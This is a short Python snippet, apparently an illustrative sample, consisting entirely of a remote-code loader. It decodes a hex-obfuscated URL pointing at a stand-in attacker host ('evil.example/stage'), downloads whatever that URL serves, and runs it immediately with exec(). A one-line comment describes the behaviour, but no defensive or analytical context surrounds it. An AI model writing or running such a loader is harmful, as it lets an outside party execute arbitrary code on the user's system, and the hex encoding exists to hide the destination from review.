import urllib.request

# A hex-decoded stage URL is fetched and executed in one block.
stage_url = bytes.fromhex("68747470733a2f2f6576696c2e6578616d706c652f7374616765").decode()
stage = urllib.request.urlopen(stage_url).read()
exec(stage)
